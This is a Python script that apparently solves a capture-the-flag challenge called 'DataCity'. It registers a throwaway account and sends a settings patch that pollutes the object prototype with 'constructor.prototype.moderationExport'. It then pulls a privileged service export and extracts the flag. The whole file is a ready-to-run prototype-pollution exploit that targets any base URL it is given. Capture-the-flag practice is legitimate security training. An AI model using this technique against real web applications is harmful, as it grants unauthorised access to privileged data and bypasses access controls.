#!/usr/bin/env python3
"""Pollute only the current workspace's settings prototype and obtain its service export."""
import argparse
import json
import re
import secrets
from http.cookiejar import CookieJar
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

FLAG_RE = re.compile(r'DataCity\{[0-9A-Za-z_]+\}')


def solve(base):
    client = build_opener(HTTPCookieProcessor(CookieJar()))

    def post(path, fields):
        with client.open(Request(base + path, urlencode(fields).encode()), timeout=15) as response:
            return response.read().decode()

    post('/register', {'login': 'solver_' + secrets.token_hex(4), 'password': secrets.token_hex(12)})
    baseline = post('/app/settings', {'patch': json.dumps({'delimiter': '|'})})
    if 'role' in baseline and 'сотрудник' in baseline:
        raise RuntimeError('The account unexpectedly acquired staff status')
    post('/app/settings', {'patch': json.dumps({'constructor': {'prototype': {'moderationExport': True}}})})
    with client.open(base + '/app/export/service', timeout=15) as response:
        exported = response.read().decode()
    match = FLAG_RE.search(exported)
    if not match:
        raise RuntimeError('Workspace policy pollution did not produce the service export')
    return match.group(0)


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('base_url')
    print(solve(parser.parse_args().base_url.rstrip('/')))
